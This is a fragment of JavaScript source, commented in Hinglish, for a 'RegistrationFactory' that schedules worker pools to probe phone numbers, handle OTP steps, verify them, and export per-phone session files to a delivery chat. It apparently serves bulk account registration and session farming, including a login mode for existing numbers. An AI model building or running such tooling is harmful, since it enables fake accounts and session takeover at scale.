          otpBot: `factory:${item.mode}:${String(item.source?.name || 'fb').slice(0, 10)}`,
          isNew: item.mode !== 'login',
          exportObj: res.exportObj,
          fileName: `toing-${phone}.json`,
          deliveryChatId: cfg.deliveryChatId || cfg.primaryOwnerId || '',
          cooldownDays: cfg.usedCooldownDays || 30,
          durationMs: Date.now() - item.sentAt,
        });

        this.stats.exported += 1;
        this._setActivity(phone, STAGES.DONE, { mode: item.mode, detail: `#${committed?.sessionId || '?'}` });
        this._log('info', `✅ SESSION ${phone} (${item.mode}) — ${(item.latencyMs / 1000).toFixed(1)}s`);
        // Done entries ko 2 min baad list se hatao (panel saaf rahe)
        setTimeout(() => this._drop(phone), 120_000).unref?.();

        if (typeof this.onSession === 'function') {
          try {
            await this.onSession({
              phone,
              mode: item.mode,
              sessionId: committed?.sessionId || 0,
              fileName: committed?.fileName || '',
              latencyMs: item.latencyMs || 0,
              sourceName: String(item.source?.name || ''),
            });
          } catch { /* callback optional */ }
        }
      } catch (err) {
        this.stats.exportFails += 1;
        this._log('error', `export ${phone}: ${String(err?.message || err).slice(0, 90)}`);
        this._setActivity(phone, STAGES.FAIL, { detail: 'export error' });
        this._drop(phone);
      }
    }
  }

  // ── Public API ──────────────────────────────────────────────────────────
  async start() {
    if (this.running) return { ok: true, alreadyRunning: true };
    const sources = this.db.listFirebaseRunSources();
    if (!sources.length) return { ok: false, reason: 'no_sources', error: 'Koi Firebase source nahi hai' };

    const cfg = this.getRuntimeConfig();
    this.running = true;
    this.stopRequested = false;
    this.startedAt = Date.now();

    const probe = clamp(cfg.factoryProbeWorkers ?? 6, 1, 60);
    const send = clamp(cfg.factorySendWorkers ?? 6, 1, 60);
    const receive = clamp(cfg.factoryReceiveWorkers ?? 2, 1, 20);
    const verify = clamp(cfg.factoryVerifyWorkers ?? 4, 1, 60);
    const exportW = clamp(cfg.factoryExportWorkers ?? 4, 1, 60);

    this.poller = new PollTuner({
      minMs: cfg.factoryTickMinMs ?? 400,
      maxMs: cfg.factoryTickMaxMs ?? 3_000,
      startMs: cfg.factoryTickStartMs ?? 1_200,
    });

    this._workers = [this._stockLoop()];
    for (let i = 0; i < probe; i++) this._workers.push(this._probeWorker(i + 1));
    for (let i = 0; i < send; i++) this._workers.push(this._sendWorker(i + 1));
    for (let i = 0; i < receive; i++) this._workers.push(this._receiveWorker(i + 1));
    for (let i = 0; i < verify; i++) this._workers.push(this._verifyWorker(i + 1));
    for (let i = 0; i < exportW; i++) this._workers.push(this._exportWorker(i + 1));

    this._log('info', `🏭 FACTORY start — probe:${probe} send:${send} receive:${receive} verify:${verify} export:${exportW}`);
    this._log('info', '   existing numbers bhi chalenge (login mode) — koi skip nahi');

    return {
      ok: true,
      mode: 'factory',
      workers: { probe, send, receive, verify, export: exportW },
      sources: sources.length,
    };
  }

  async stop({ gracefulMs = 10_000 } = {}) {
    this.stopRequested = true;
    await Promise.race([
      Promise.allSettled(this._workers).catch(() => {}),
      sleep(Math.max(500, Number(gracefulMs) || 10_000)),
    ]);
    for (const stage of Object.values(this.queues)) stage.clear();
    for (const entry of [...this.activity.keys()]) {
      try { this.db.releaseClaim(entry, -1); } catch { /* ignore */ }
    }
    this.activity.clear();
    this._workers = [];
    this.running = false;
    this._log('info', '🛑 FACTORY stopped');
    return { ok: true };
  }

  getSnapshot() {
    const now = Date.now();
    const elapsedSec = this.startedAt ? Math.max(1, Math.round((now - this.startedAt) / 1000)) : 0;
    const stages = this.byStage();
    const rate = elapsedSec ? Number(((this.stats.exported / elapsedSec) * 60).toFixed(2)) : 0;

    const fmt = (list) => list.map((e) => ({
      phone: e.phone,
      mode: e.mode || '',
      ageSec: Math.round((now - e.since) / 1000),
      detail: e.detail || '',
    }));

    return {
      running: this.running,
      mode: 'factory',
      elapsedSec,
      ratePerMinute: rate,
      stock: this.stock.size,
      tickMs: this.poller.ms,
      queues: {
        probe: this.stock.size, // stock hi probe ka backlog hai
        send: this.queues.send.size,
        receive: this.queues.receive.size,
        verify: this.queues.verify.size,
        export: this.queues.export.size,
      },
      stages: {
        queued: fmt(stages[STAGES.QUEUED] || []),
        probing: fmt(stages[STAGES.PROBING] || []),
        sending: fmt(stages[STAGES.SENDING] || []),
        receiving: fmt(stages[STAGES.RECEIVING] || []),
        verifying: fmt(stages[STAGES.VERIFYING] || []),
        exporting: fmt(stages[STAGES.EXPORTING] || []),
      },
      counts: {
        queued: (stages[STAGES.QUEUED] || []).length,
        probing: (stages[STAGES.PROBING] || []).length,
        sending: (stages[STAGES.SENDING] || []).length,
        receiving: (stages[STAGES.RECEIVING] || []).length,
        verifying: (stages[STAGES.VERIFYING] || []).length,
        exporting: (stages[STAGES.EXPORTING] || []).length,
      },
      stats: { ...this.stats },
      panels: this.panels.snapshot(),
      lastPoolError: this._lastPoolError,
      exhausted: Boolean(this.exhausted),
      exhaustion: this._exhaustionDiag || null,
      recent: this.events.slice(-10),
    };
  }
}

export default RegistrationFactory;
